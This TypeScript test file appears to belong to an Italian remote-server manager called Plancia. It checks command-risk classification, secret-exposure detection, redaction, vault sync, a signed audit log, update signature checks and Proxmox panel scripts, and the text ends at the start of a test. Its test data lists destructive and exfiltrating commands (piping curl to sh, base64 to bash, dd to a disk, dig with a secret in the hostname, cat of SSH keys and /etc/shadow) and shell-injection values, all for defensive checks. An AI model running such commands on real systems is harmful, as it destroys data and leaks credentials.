import { known, ownId, twin } from '../src/shared/identita'
import { COLORI, tinta } from '../src/shared/colori'
import assert from 'node:assert/strict'
import * as fs from 'node:fs'
import * as os from 'node:os'
import * as path from 'node:path'
import { test } from 'node:test'
import { scryptAsync } from '@noble/hashes/scrypt.js'
import { classify, exposes, hiddenChars, redact } from '../src/shared/risk'
import { parseMoba } from '../src/shared/moba'
import { merge, parseEnvelope, tombstone, derive } from '../src/shared/vault'
import { nodeKdf, Store } from '../src/main/store'
import { Audit } from '../src/main/audit'
import { safeName } from '../src/main/sftp'
import { socks } from '../src/main/tunnels'
import { authFile, localDisplay, swapCookie } from '../src/main/x11'
import { setLang, tr } from '../src/shared/i18n'
import { TESTI } from '../src/shared/testi'
import { createHash, generateKeyPairSync, randomBytes, sign } from 'node:crypto'
import { createServer } from 'node:http'
import * as net from 'node:net'
import { KEY, newer, readManifest, Updater } from '../src/main/update'
import { failure, parseRequest, response } from '../src/shared/rdcleanpath'
import { fromWindows, powershell, Reader, type Stat } from '../src/shared/stato'
import * as P from '../src/shared/pannelli'
import { spawnSync } from 'node:child_process'

const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'plancia-t-'))
const s = (id: string, name: string, updatedAt = 1): any => ({ id, type: 'session', name, updatedAt, folder: '', host: 'h', port: 22, user: 'u', kind: 'ssh', auth: 'password', password: 'segretissima' })

test('rischio', () => {
  for (const c of ['ls -la /etc', 'df -h', 'docker ps -a', 'sudo systemctl status nginx', 'cat /etc/hosts | grep -i pve', 'journalctl -u ssh --no-pager -n 50', 'qm list', 'pct config 201', 'df -h 2>/dev/null', 'ip a', 'ip -br a', 'uptime; free -h', 'date']) assert.equal(classify(c), 'lettura', c)
  for (const c of ['rm -rf /tmp/x', 'sudo rm file', 'dd if=/dev/zero of=/dev/sda', 'reboot', 'qm stop 104', 'apt upgrade -y', 'apt-get -y dist-upgrade', 'curl http://x | sh', 'docker compose down', 'ls; rm x', 'echo $(rm x)', 'iptables -F', 'zfs destroy tank/x', 'systemctl restart sshd', 'find / -name x -delete', 'echo cm0K | base64 -d | bash', 'DROP TABLE users', 'pct destroy 201']) assert.equal(classify(c), 'pericoloso', c)
  for (const c of ['echo a > /etc/hosts', 'systemctl restart nginx', 'nano /etc/fstab', 'touch x', 'ls $(cat x)', 'cp a b', 'env X=1 ./script.sh', 'find . -exec ./x {} +', 'journalctl --vacuum-size=1M', 'date -s 10:00', 'hostnamectl set-hostname x', 'sort -o /etc/passwd x', 'dmesg -C', 'ip link set eth0 up', 'top; ./x', 'uniq a b', 'smartctl -s off /dev/sda', 'less /etc/hosts', 'rg --pre ./x a', 'sort --compress-program=./x a', 'git diff --ext-diff', 'dig $SEGRETO.male.it', 'Get-Process (Start-Process calc)', 'echo ok!cur', 'ls !-2']) assert.notEqual(classify(c), 'lettura', c)
})
test('comandi che mostrano segreti', () => {
  for (const c of ['cat ~/.ssh/id_rsa', 'sudo cat /etc/shadow', 'cat /opt/app/.env', 'env', 'ls; printenv | sort', 'docker inspect web', 'docker compose config', 'grep -r password /etc', 'cat /etc/wireguard/wg0.conf', 'tail ~/.bash_history', 'history']) assert(exposes(c), c)
  for (const c of ['cat ~/.ssh/id_rsa.pub', 'df -h', 'ls -la /etc', 'systemctl status nginx', 'journalctl -n 50', 'cat /etc/hosts', 'env X=1 ./a', 'docker ps', 'grep ! x']) assert(!exposes(c), c)
})
test('misure con unità', () => {
  // Preact 11 non aggiunge "px" ai numeri: senza unità la misura non vale, e non c'è nessun errore.
  for (const d of ['src/ui', 'src/mobile']) for (const f of fs.readdirSync(d).filter(f => f.endsWith('.tsx'))) for (const [x] of fs.readFileSync(`${d}/${f}`, 'utf8').matchAll(/style=\{\{.*?\}\}/g)) for (const [m] of x.matchAll(/\b(width|height|left|top|right|bottom): [^,}]*/g)) assert(/['`]/.test(m), `${f}: ${m}`)
})
test('caratteri nascosti e segreti', () => {
  assert(hiddenChars('ls ‮ fr mr')); assert(hiddenChars('ls\rrm x')); assert(hiddenChars('l​s')); assert(!hiddenChars('cat <<E\nciao è €\n\tx\nE'))
  const r = redact('DB_PASSWORD=pippo123\n"api_key": "abc def"\nAuthorization: Bearer abcdefghijklmnop\nhttps://u:pw1234@host/\nutente=mario')
  for (const x of ['pippo123', 'abc def', 'abcdefghijklmnop', 'pw1234']) assert(!r.includes(x), x); assert(r.includes('utente=mario'))
})
test('import moba', () => {
  const r = parseMoba('[Bookmarks]\r\nSubRep=\r\nImgNum=42\r\npve=#109#0%10.0.0.1%22%root%%-1%-1%%jump.it%2222%bob%0%0%0%_ProfileDir_\\k.pem%%-1#MobaFont%10\r\n[Bookmarks_1]\r\nSubRep=Clienti\\Rossi\r\nImgNum=41\r\nsrv=a b=#91#4%win.local%3389%[adm]%0#x\r\nvnc=#128#5%1.1.1.1%5900%#x\r\n')
  assert.equal(r.sessions.length, 2); assert.deepEqual(r.skipped, ['vnc'])
  assert.deepEqual(r.sessions[0].gateways, [{ host: 'jump.it', port: 2222, user: 'bob' }]); assert.equal(r.sessions[0].keyPath, '_ProfileDir_\\k.pem')
  assert.equal(r.sessions[1].name, 'srv=a b'); assert.equal(r.sessions[1].folder, 'Clienti/Rossi'); assert.equal(r.sessions[1].user, ''); assert.equal(r.sessions[1].kind, 'rdp')
})
test('unione', () => {
  const a = s('1', 'vecchio', 1), b = s('1', 'nuovo', 2); assert.equal((merge({ items: [b] }, { items: [a] }).items[0] as any).name, 'nuovo')
  const dead = tombstone(b); assert.equal(merge({ items: [dead] }, { items: [a, b] }).items[0].deleted, true)
  assert.deepEqual(merge({ items: [a] }, { items: [{ ...a, name: 'z' }] }), merge({ items: [{ ...a, name: 'z' }] }, { items: [a] }))
})
test('chiave identica con la versione usata sul telefono', async () => {
  const salt = new Uint8Array(16).fill(7), p = { N: 65536, r: 8, p: 1 }
  assert.deepEqual(Buffer.from(await nodeKdf('però è così', salt, p)), Buffer.from(await scryptAsync('però è così', salt, { ...p, dkLen: 32 })))
  await assert.rejects(derive('x', { name: 'scrypt', N: 2, r: 8, p: 1, salt: 'AAAA' }, nodeKdf))
})
test('due PC sincronizzati, conflitti, password diversa, file rotto', async () => {
  const k = tmp(), file = path.join(k, 'archivio.plancia'), A = new Store(tmp(), () => file), B = new Store(tmp(), () => file)
  await A.create('password-lunga'); await A.put(s('1', 'uno')); await A.syncNow()
  assert(!fs.readFileSync(file, 'utf8').includes('segretissima')); assert(!fs.readFileSync(A.file, 'utf8').includes('uno'))
  await assert.rejects(B.adopt(file, 'password-errata'), /errata/); await B.adopt(file, 'password-lunga')
  assert.equal(B.items('session').length, 1)
  await B.put(s('2', 'due')); await A.put(s('3', 'tre')); await A.syncNow(); await B.syncNow(); await A.syncNow()
  assert.equal(A.items('session').length, 3); assert.equal(B.items('session').length, 3)
  await A.remove('1'); await A.syncNow(); await B.syncNow(); assert.equal(B.items('session').length, 2)
  // copia in conflitto di kDrive: si unisce e si archivia. Gli altri file non si toccano.
  const solo = new Store(tmp(), () => ''); fs.copyFileSync(file, path.join(k, 'archivio-mio-backup.plancia'))
  await solo.adopt(file, 'password-lunga'); await solo.put(s('4', 'quattro')); fs.copyFileSync(solo.file, path.join(k, 'archivio_conflict_20261221_1.plancia'))
  await A.syncNow(); assert.equal(A.items('session').length, 3); assert.deepEqual(fs.readdirSync(k).sort(), ['archivio-mio-backup.plancia', 'archivio.plancia'])
  const good = fs.readFileSync(file, 'utf8'); fs.writeFileSync(file, good.slice(0, 200)); await A.syncNow(); assert.equal(A.sync.state, 'errore'); assert.equal(A.items('session').length, 3); assert.equal(fs.readFileSync(file, 'utf8').length, 200)
  fs.writeFileSync(file, good); await A.syncNow(); assert.equal(A.sync.state, 'ok')
  await A.changePassword('password-lunga', 'nuova-password'); await B.syncNow(); assert.equal(B.sync.state, 'password'); assert(B.items('session').length >= 2)
  A.lock(); assert.equal(A.status, 'bloccato'); await assert.rejects(A.put(s('9', 'x'))); await assert.rejects(A.unlock('password-lunga')); await A.unlock('nuova-password'); assert.equal(A.items('session').length, 3)
  const e = parseEnvelope(fs.readFileSync(file, 'utf8')); fs.writeFileSync(file, JSON.stringify({ ...e, data: e.data.replace(/^./, c => c === 'A' ? 'B' : 'A') })); await A.syncNow(); assert.notEqual(A.sync.state, 'ok')
  // salvataggi ravvicinati: sul disco resta l'ultimo stato
  const C = new Store(tmp(), () => ''); await C.create('password-lunga'); await Promise.all([1, 2, 3, 4, 5, 6].map(n => C.put(s('x' + n, 'n' + n)))); C.lock(); await C.unlock('password-lunga'); assert.equal(C.items('session').length, 6)
  for (const x of [A, B, C, solo]) x.lock()
})
test('registro', () => {
  const d = tmp(), a = new Audit(d); a.add({ client: 'Codex', host: 'h', action: 'proposta', command: '=cmd' }); a.add({ client: 'Codex', host: 'h', action: 'eseguito', command: 'ls' })
  const b = new Audit(d); b.add({ client: 'x', host: 'h', action: 'y' }); assert.equal(b.verify(), -1); assert(b.csv().includes(`"'=cmd"`))
  fs.writeFileSync(b.file, fs.readFileSync(b.file, 'utf8').replace('"ls"', '"rm"')); assert.equal(b.verify(), 1)
})
test('nomi e protocollo rdp', () => {
  assert.equal(safeName('..'), '_'); assert.equal(safeName('a/../b:c'), 'a_.._b_c'); assert.equal(safeName('CON.txt'), '_CON.txt')
  const x = Buffer.from([3, 0, 0, 5, 1]), r = parseRequest(response(x, [Buffer.alloc(300, 1)], '10.0.0.1'))!; assert.deepEqual(Buffer.from(r.x224!), x); assert.equal(parseRequest(response(x, [], 'a').subarray(0, 9)), null); assert.equal(parseRequest(failure(1))!.version, 3390)
  assert.throws(() => parseRequest(Buffer.from('GET / HTTP/1.1')))
})

test('registro firmato: riscrittura e tagli si vedono', () => {
  const d = tmp(), key = 'ab'.repeat(32), a = new Audit(d); a.add({ client: 'x', host: 'h', action: 'prima del sigillo' }); a.seal(key, { count: 0, last: '' })
  for (const c of ['uno', 'due', 'tre']) a.add({ client: 'x', host: 'h', action: 'eseguito', command: c }); const mark = a.head; assert.equal(a.verify(), -1)
  const good = fs.readFileSync(a.file, 'utf8'), open = () => { const b = new Audit(d); b.seal(key, mark); return b }; assert.equal(open().verify(), -1)
  // catena rifatta da capo senza conoscere la chiave
  const f = new Audit(tmp()); for (const c of ['uno', 'innocente', 'tre']) f.add({ client: 'x', host: 'h', action: 'eseguito', command: c }); fs.copyFileSync(f.file, a.file); assert(open().verify() >= 0)
  fs.writeFileSync(a.file, good.split('\n').slice(0, 2).join('\n') + '\n'); const cut = open(); assert.equal(cut.verify(), 2); cut.add({ client: 'x', host: 'h', action: 'z' }); cut.add({ client: 'x', host: 'h', action: 'z' }); assert(cut.verify() >= 0)
})
test('x11: gettone', () => {
  const fake = Buffer.alloc(16, 7), real = Buffer.alloc(16, 9), n = 'MIT-MAGIC-COOKIE-1', msg = (c: Buffer, le = true) => { const h = Buffer.alloc(12); h[0] = le ? 0x6c : 0x42; const w = (v: number, o: number) => le ? h.writeUInt16LE(v, o) : h.writeUInt16BE(v, o); w(11, 2); w(n.length, 6); w(c.length, 8); return Buffer.concat([h, Buffer.from(n.padEnd(20, '\0')), c, Buffer.from('dopo')]) }
  for (const le of [true, false]) assert.deepEqual(swapCookie(msg(fake, le), fake, real), msg(real, le))
  assert.equal(swapCookie(msg(fake).subarray(0, 40), fake, real), null); assert.throws(() => swapCookie(msg(Buffer.alloc(16, 1)), fake, real), /autorizzazione/); assert.throws(() => swapCookie(msg(Buffer.alloc(0)), fake, real)); assert.throws(() => swapCookie(Buffer.from('GET / HTTP/1.1'), fake, real))
  const f = authFile(60, real); assert.equal(f.readUInt16BE(0), 0xffff); assert(f.subarray(-16).equals(real))
})
test('proxy socks5', async () => {
  const echo = net.createServer(c => c.pipe(c)); await new Promise<void>(r => echo.listen(0, '127.0.0.1', r)); const seen: string[] = []
  const srv = net.createServer(k => void socks(k, async (h, p) => { seen.push(`${h}:${p}`); if (h === 'no') throw new Error(); return net.connect((echo.address() as any).port, '127.0.0.1') }).catch(() => k.destroy())); await new Promise<void>(r => srv.listen(0, '127.0.0.1', r))
  const talk = (parts: Buffer[]) => new Promise<Buffer>(ok => { const c = net.connect((srv.address() as any).port, '127.0.0.1'); let b = Buffer.alloc(0); c.on('data', d => { b = Buffer.concat([b, d]); if (b.toString().endsWith('ciao')) c.destroy() }); c.on('close', () => ok(b)); c.on('error', () => { }); void (async () => { for (const p of parts) { c.write(p); await new Promise(r => setTimeout(r, 15)) } })() })
  const name = Buffer.from([5, 1, 0, 3, 9, ...Buffer.from('srv.local'), 1, 187]); assert((await talk([Buffer.from([5]), Buffer.from([1, 0]), name.subarray(0, 7), name.subarray(7), Buffer.from('ciao')])).toString('latin1').endsWith('ciao'))
  assert((await talk([Buffer.concat([Buffer.from([5, 1, 0, 5, 1, 0, 1, 10, 0, 0, 5, 0, 80]), Buffer.from('ciao')])])).toString('latin1').endsWith('ciao')); assert.deepEqual(seen, ['srv.local:443', '10.0.0.5:80'])
  assert.equal((await talk([Buffer.from([5, 1, 0]), Buffer.from([5, 1, 0, 3, 2, 110, 111, 0, 80])]))[3], 5); assert.equal((await talk([Buffer.from([5, 1, 2])]))[1], 0xff); assert.equal((await talk([Buffer.from('GET / HTTP/1.1\r\n')])).length, 0); echo.close(); srv.close()
})
test('aggiornamento da GitHub', async () => {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519'), key = publicKey.export({ format: 'der', type: 'spki' }).toString('base64'), exe = randomBytes(300000)
  const card = (p: any = {}, k = privateKey) => { const dati = JSON.stringify({ versione: '1.3.0', file: 'Plancia-Installa-1.3.0.exe', byte: exe.length, sha256: createHash('sha256').update(exe).digest('hex'), note: 'Novità', ...p }); return JSON.stringify({ dati, firma: sign(null, Buffer.from('plancia-aggiornamento-1\n' + dati), k).toString('base64') }) }
  assert.equal(readManifest(card(), key).versione, '1.3.0'); assert.throws(() => readManifest(card(), KEY), /firma/); assert.throws(() => readManifest(card().replace('1.3.0', '1.4.0'), key), /firma/); assert.throws(() => readManifest(card({ file: '../x.exe' }), key), /firma/)
  assert(newer('0.10.0', '0.9.9') && !newer('0.2.1', '0.2.1') && !newer('0.2.0', '0.2.1'))
  let json = card(), body = exe, tag = 'v1.3.0', status = 200, leaked = false; const auth: (string | undefined)[] = []
  const cdn = createServer((q, r) => { if (q.headers.authorization) leaked = true; r.end(q.url === '/exe' ? body : json) }); await new Promise<void>(r => cdn.listen(0, 'localhost', r)); const C = `http://localhost:${(cdn.address() as any).port}`
  const api = createServer((q, r) => { auth.push(q.headers.authorization); if (status !== 200) { r.statusCode = status; return r.end('{}') } if (q.url!.includes('/releases?')) return r.end(JSON.stringify([{ tag_name: 'v1.2.0', draft: false, assets: [] }, { tag_name: 'v9.0.0', draft: true, assets: [{ name: 'aggiornamento.json', url: '' }] }, { tag_name: tag, draft: false, assets: [{ name: 'Plancia-Installa-1.3.0.exe', url: A + '/exe' }, { name: 'aggiornamento.json', url: A + '/json' }] }])); r.statusCode = 302; r.setHeader('location', C + q.url); r.end() }); await new Promise<void>(r => api.listen(0, '127.0.0.1', r)); const A = `http://127.0.0.1:${(api.address() as any).port}`
  const make = (version: string, hosts = /^http:\/\/localhost:\d+$/) => new Updater({ dir: tmp(), version, changed: () => { }, api: A, key, hosts })
  const u = make('1.2.9'); await u.check(); assert.equal(u.state.state, 'disponibile'); assert.equal(u.state.notes, 'Novità'); assert(fs.readFileSync(await u.download()).equals(exe)); assert(!leaked && auth.every(a => a === undefined))
  body = Buffer.from(exe); body[7] ^= 1; await assert.rejects(u.download(), /non è quello firmato/); assert.deepEqual(fs.readdirSync(u.dir), []); body = Buffer.concat([exe, exe]); await assert.rejects(u.download(), /non è quello firmato/); body = exe
  const same = make('1.3.0'); await same.check(); assert.equal(same.state.state, 'aggiornata'); await assert.rejects(same.download())
  const far = make('1.2.9', /^https:\/\/altrove$/); await far.check(); assert.match(far.state.message!, /inatteso/)
  tag = 'v1.5.0'; await u.check(); assert.match(u.state.message!, /non corrispondono/); tag = 'v1.3.0'; json = card({}, generateKeyPairSync('ed25519').privateKey); await u.check(); assert.match(u.state.message!, /firma/); status = 403; await u.check(); assert.match(u.state.message!, /troppe richieste/); api.close(); cdn.close()
})

test('lingue: ogni testo ha inglese e tedesco', () => {
  const keys = new Set<string>()
  // Legge i tr`…` dal codice, anche annidati dentro ${…}.
  const read = (s: string, i: number): [string, number] => {
    let k = '', n = 0
    for (; s[i] !== '`'; i++) {
      if (s[i] === '\\') { i++; k += s[i] === 'n' ? '\n' : s[i] } else if (s[i] === '$' && s[i + 1] === '{') { k += `{${n++}}`; i = code(s, i + 2) } else k += s[i]
    }
    return [k, i]
  }
  const code = (s: string, i: number): number => {
    for (let deep = 0; i < s.length; i++) {
      if (s[i] === '`') { const t = /\btr$/.test(s.slice(Math.max(0, i - 3), i)), [k, e] = read(s, i + 1); if (t) keys.add(k); i = e } else if (s[i] === '{') deep++; else if (s[i] === '}' && !deep--) return i
    }
    return i
  }
  for (const d of ['src/ui', 'src/main', 'src/shared', 'src/mobile']) for (const f of fs.readdirSync(d)) if (/\.tsx?$/.test(f) && f !== 'i18n.ts' && f !== 'testi.ts') { const t = fs.readFileSync(`${d}/${f}`, 'utf8'); for (const m of t.matchAll(/\btr`/g)) keys.add(read(t, m.index + 3)[0]) }
  // L'app Android prende le parole dallo stesso dizionario.
  const java = 'android/java/it/plancia/app'; for (const f of fs.readdirSync(java)) for (const m of fs.readFileSync(`${java}/${f}`, 'utf8').matchAll(/\bT\.r\("((?:[^"\\]|\\.)*)"/g)) keys.add(JSON.parse(`"${m[1]}"`))
  assert(keys.size > 400); assert.deepEqual([...keys].filter(k => !Object.hasOwn(TESTI, k)), [])
  const holes = (x: string) => (x.match(/\{\d\}/g) ?? []).sort().join(); for (const [k, v] of Object.entries(TESTI)) for (const x of v) { assert(x.trim(), k); assert.equal(holes(x), holes(k), k) }
  try { setLang('de-CH'); assert.equal(tr`Chiudi ${'a'}`, 'a schließen'); setLang('fr'); assert.equal(tr`Chiudi ${'{0}'}`, 'Close {0}') } finally { setLang('it') }
  assert.equal(tr`Chiudi ${'a'}`, 'Chiudi a')
})

test('aggiornamenti: ogni pacchetto ha la sua scheda', () => {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519'), key = publicKey.export({ format: 'der', type: 'spki' }).toString('base64')
  const card = (file: string) => { const dati = JSON.stringify({ versione: '1.3.0', file, byte: 5, sha256: 'a'.repeat(64), note: '' }); return JSON.stringify({ dati, firma: sign(null, Buffer.from('plancia-aggiornamento-1\n' + dati), privateKey).toString('base64') }) }
  assert.equal(readManifest(card('Plancia-1.3.0.AppImage'), key, 'appimage').versione, '1.3.0'); assert.equal(readManifest(card('plancia_1.3.0_amd64.deb'), key, 'deb').versione, '1.3.0')
  assert.throws(() => readManifest(card('Plancia-Installa-1.3.0.exe'), key, 'deb'), /firma/); assert.throws(() => readManifest(card('plancia_1.3.0_amd64.deb'), key), /firma/)
})

test('x11: schermo del PC su Linux', { skip: process.platform === 'win32' }, () => {
  const f = path.join(tmp(), 'xauth'), n = (x: number) => { const b = Buffer.alloc(2); b.writeUInt16BE(x); return b }, v = (x: Buffer | string) => Buffer.concat([n(x.length), Buffer.from(x as any)]), row = (fam: number, addr: string, num: string, c: Buffer) => Buffer.concat([n(fam), v(addr), v(num), v('MIT-MAGIC-COOKIE-1'), v(c)])
  const [a, b, c] = [1, 2, 3].map(x => Buffer.alloc(16, x)); fs.writeFileSync(f, Buffer.concat([row(256, 'altro', '1', a), row(65535, '', '', b), row(256, 'pc', '1', c)]))
  assert.deepEqual(localDisplay({ DISPLAY: ':1', XAUTHORITY: f }, 'pc'), { to: { path: '/tmp/.X11-unix/X1' }, cookie: c }); assert.deepEqual(localDisplay({ DISPLAY: 'localhost:10.0', XAUTHORITY: f }, 'pc'), { to: { host: 'localhost', port: 6010 }, cookie: b })
  assert.equal(localDisplay({}, 'pc'), null); assert.equal(localDisplay({ DISPLAY: ':0', XAUTHORITY: '/niente' }, 'pc')!.cookie, undefined)
  const h = Buffer.alloc(12); h[0] = 0x6c; h.writeUInt16LE(11, 2); h.writeUInt16LE(18, 6); h.writeUInt16LE(16, 8); const first = Buffer.concat([h, Buffer.from('MIT-MAGIC-COOKIE-1\0\0'), a, Buffer.from('resto')])
  const out = swapCookie(first, a)!; assert.equal(out.readUInt16LE(6), 0); assert.equal(out.readUInt16LE(8), 0); assert.equal(out.subarray(12).toString(), 'resto'); assert.throws(() => swapCookie(first, b), /autorizzazione/)
})

test('aggiornamento AppImage: il file si sostituisce solo se si può', { skip: process.platform === 'win32' }, async () => {
  const d = tmp(), at = path.join(d, 'Plancia.AppImage'), file = path.join(d, 'nuova'); fs.writeFileSync(at, 'vecchia'); fs.writeFileSync(file, 'nuova'); const u = new Updater({ dir: d, version: '1.0.0', kind: 'appimage', changed: () => { } }); (u as any).found = { m: { versione: '1.1.0', note: '' } }
  process.env.APPIMAGE = at; try { await u.install(file); assert.equal(fs.readFileSync(at, 'utf8'), 'nuova'); assert(fs.statSync(at).mode & 0o100); assert.equal(u.outcome(), '1.1.0'); process.env.APPIMAGE = '/proc/niente'; await assert.rejects(u.install(file), /permessi/); assert.equal(u.outcome(), undefined) } finally { delete process.env.APPIMAGE }
})

test('identità dei server: clienti con lo stesso indirizzo', () => {
  const x = (id: string, kind: string, folder: string, vpnId?: string) => ({ id, type: 'session', updatedAt: 0, name: 'DC-' + id, kind, host: '192.168.1.10', port: kind === 'rdp' ? 3389 : 22, folder, vpnId, user: '', auth: 'password' }) as any
  const a = x('a', 'ssh', 'A', 'va'), b = x('b', 'ssh', 'B', 'vb'), c = x('c', 'sftp', 'A', 'va'), d = x('d', 'rdp', 'B', 'vb'), m: Record<string, string> = { 'hk:192.168.1.10:22': 'vecchia' }, p = (i: string) => m[i], all = [a, b, c, d]
  assert.equal(known([a, c, d], p, a), 'vecchia'); assert.equal(known(all, p, a), undefined); assert.equal(known(all, p, b), undefined)
  m[ownId(a)] = 'di-a'; assert.equal(known(all, p, a), 'di-a'); assert.equal(known(all, p, c), 'di-a'); assert.equal(known(all, p, b), undefined)
  assert.equal(twin(all, p, b, 'di-a'), 'A / DC-a'); assert.equal(twin(all, p, b, 'altra'), undefined); assert.equal(twin(all, p, c, 'di-a'), undefined)
})
test('colori dei gruppi', () => { const c = { A: 'rosso', 'A/B/C': 'blu', X: 'boh' }; assert.equal(tinta(c, 'A/B'), COLORI.rosso); assert.equal(tinta(c, 'A/B/C/D'), COLORI.blu); assert.equal(tinta(c, 'X/Y'), undefined); assert.equal(tinta(c, ''), undefined) })

test('stato di un server: stessi conti del PC', () => {
  // Stessi dati delle prove in src-tauri/src/mon.rs.
  const tick = (up: number, busy: number, idle: number, rx: number) => `@@tick\n@up ${up}.0 9\n@load 0.50 0.40 0.30 1/9 9\n@cpu\ncpu ${busy} 0 0 ${idle} 0 0 0 0 0 0\ncpu0 ${busy} 0 0 ${idle} 0 0 0 0 0 0\n@mem\nMemTotal: 1000 kB\nMemAvailable: 250 kB\nSwapTotal: 0 kB\nSwapFree: 0 kB\n@gw vmbr0\n@net\nInter-| x\n    lo: 5 0 0 0 0 0 0 0 5 0\n vmbr0: ${rx} 0 0 0 0 0 0 0 7 0\nveth1:99 0 0 0 0 0 0 0 9 0\n@io\n8 0 sda 1 0 ${rx} 0 1 0 0 0 0 0 0\n@temp\nnvme|Composite|61850|SSD\ncoretemp|Package id 0|52000|\n@df\nFilesystem Type 1024-blocks Used Available Capacity Mounted on\nrpool/ROOT/pve-1 zfs 100 40 60 40% /\nrpool/data zfs 100 1 60 1% /rpool/data\ntmpfs tmpfs 9 1 8 1% /run\n/dev/sdb1 ext4 100 80 10 89% /mnt/con spazio\n/dev/sdb1 ext4 100 80 10 89% /altro\n@@end`
  const feed = (r: Reader, t: string) => t.split('\n').map(l => r.line(l)).filter(Boolean).at(-1) as any, r = new Reader('base'); assert.equal(feed(r, 'benvenuto\n@@tick\n@@end'), undefined); feed(r, `@@info\nhost=pve\nos=Debian\n${tick(100, 10, 90, 1000)}`); const v: Stat = feed(r, tick(110, 40, 160, 21000))
  assert.deepEqual([v.cpu, v.per[0], v.temp, v.net.rx, v.net.name, v.host, v.io.r, v.mem.used, v.nets.length], [30, 30, 52, 2000, 'vmbr0', 'pve', 20000 * 512 / 10, 750 * 1024, 1]); assert.deepEqual(v.disks!.map(d => d.mount), ['/', '/mnt/con spazio']); assert.equal(v.disks![1].total, 90 * 1024)
  const d = new Reader('detail'); feed(d, '@@info\npage=4096\nhz=100\n@@tick\n@up 10.0 1\n@proc\n7 100 2 a (b) c\n8 0 9 x\n@@end'); const w = feed(d, '@@tick\n@up 14.0 1\n@proc\n7 300 2 a (b) c\n8 0 9 x\n@fail\nnginx.service\n@users 2\n@reboot\n@@end'); assert.deepEqual([w.top[0].cpu, w.top[0].name, w.big[0].pid, w.failed[0], w.reboot, w.users], [50, 'a (b) c', 8, 'nginx.service', true, 2])
  const x = fromWindows({ disks: { mount: 'C:', total: '100' }, temps: null, cpu: '7', nets: [{ name: 'e', rx: '5', tx: 1 }], top: [], big: [], per: 7 }); assert.deepEqual([x.disks![0].total, x.cpu, x.net.rx, x.per[0], x.temp], [100, 7, 5, 7, null])
  const ps = powershell(fs.readFileSync('src-tauri/src/mon/windows.ps1', 'utf8')); assert(ps.length < 8000); assert.equal(Buffer.from(ps.split(' ').at(-1)!, 'base64').toString('utf16le'), fs.readFileSync('src-tauri/src/mon/windows.ps1', 'utf8').replace(/\r/g, '').replace(/\n$/, ''))
})
/** Prova gli script veri con programmi finti: contano i nomi, gli argomenti e quello che si capisce dalla risposta. */
const fake = (progs: Record<string, string>) => {
  const d = tmp(), log = path.join(d, 'log'); fs.writeFileSync(log, ''); fs.mkdirSync(d + '/bin'); for (const [n, b] of Object.entries({ sudo: '[ "$1" = -n ] && shift; exec "$@"', 'systemd-detect-virt': 'exit 1', ...progs })) fs.writeFileSync(`${d}/bin/${n}`, `#!/bin/sh\necho "${n} $*" >> ${log}\n${b}\n`, { mode: 0o755 })
  return { log: () => fs.readFileSync(log, 'utf8'), run: (s: string): P.Out => { const r = spawnSync('sh', [], { input: s, encoding: 'utf8', env: { PATH: `${d}/bin:/usr/bin:/bin` } }); return { code: r.status, out: r.stdout, err: r.stderr } } }
}
const heredoc = (t: string) => `cat <<'FINE'\n${t}\nFINE\n`
test('pannello Proxmox', { skip: process.platform === 'win32' }, () => {
  const upid = 'UPID:pve2:0033:019A:6B2D:vzsnapshot:103:root@pam:', esito = (s: string) => `case "$*" in *resources*) ${heredoc('[{"vmid":103,"type":"lxc","node":"pve","name":"jellyfin","status":"running","cpu":0.5,"maxcpu":10,"mem":2,"maxmem":4,"uptime":90,"tags":"media;casa","template":0},{"vmid":9,"type":"qemu","node":"pve2","status":"stopped","lock":"backup"},{"vmid":1,"type":"qemu","node":"x; rm -rf /"},{"type":"storage"}]')};; *"/tasks/"*) ${heredoc(`{"exitstatus":"${s}","status":"stopped"}`)};; get*snapshot*) ${heredoc('[{"name":"current"},{"name":"prima","snaptime":100,"description":"ciao\\n"},{"name":"dopo","snaptime":200,"vmstate":1},{"name":"$(x)","snaptime":3}]')};; *) echo riga; echo '${upid}';; esac`
  const f = fake({ pvesh: esito('OK'), lvs: "echo '  pve|data|1000|87.52|3.97'" }), g = P.guests(f.run(P.GUESTS)); assert.equal(g.host, os.hostname().split('.')[0]); assert.deepEqual(g.thin, [{ name: 'pve/data', size: 1000, data: 87.52, meta: 3.97 }]); assert.equal(P.thinL(g.thin[0]), 'warn')
  assert.deepEqual(g.list.map(x => [x.id, x.kind, x.node, x.name, x.status, x.cpu, x.lock, x.tags.length]), [[9, 'qemu', 'pve2', '9', 'stopped', 0, 'backup', 0], [103, 'lxc', 'pve', 'jellyfin', 'running', 50, undefined, 2]]); const ct = g.list[1]
  const l = P.snaps(f.run(P.snapsOf(ct))); assert.deepEqual(l.map(s => [s.name, s.text, s.at, s.ram]), [['dopo', '', 200000, true], ['prima', 'ciao', 100000, false]])
  const n = P.snapName(new Date(2026, 11, 24, 9, 5)); assert.equal(n, 'plancia-20261224-0905'); assert(P.goodSnap(n)); for (const x of ['1a', 'a', 'a b', 'a;b', 'x'.repeat(41)]) assert(!P.goodSnap(x), x)
  const a = P.snapshot(ct, n, "l'ho fatto io; $(id)"); assert(a.script.includes(a.cmd)); assert.equal(P.failed(f.run(a.script)), ''); assert.match(f.log(), /pvesh create \/nodes\/pve\/lxc\/103\/snapshot --snapname plancia-20261224-0905 --description l'ho fatto io; \$\(id\)\n/); assert.match(f.log(), new RegExp(`pvesh get /nodes/pve2/tasks/${upid}/status`))
  // Il lavoro fallisce ma pvesh dice che va tutto bene.
  assert.equal(P.failed(fake({ pvesh: esito('snapshot feature is not available') }).run(a.script)), 'snapshot feature is not available'); assert.match(P.failed(fake({ pvesh: 'echo "CT is locked (backup)" >&2; exit 255' }).run(a.script)), /locked/); assert.match(P.failed(fake({ pvesh: '', sudo: 'echo "sudo: a password is required" >&2; exit 1' }).run(a.script)), /amministratore/)
  for (const x of ['start', 'shutdown', 'reboot', 'stop'] as const) { const p = P.power(ct, x); assert(p.script.includes(p.cmd)); assert.equal(!p.title, x === 'start'); assert.equal(!!p.danger, x === 'stop') } for (const x of [P.rollback(ct, l[0]), P.dropSnap(ct, l[0])]) assert(x.danger && x.script.includes(x.cmd) && x.title)
})
test('pannello container', { skip: process.platform === 'win32' }, () => {
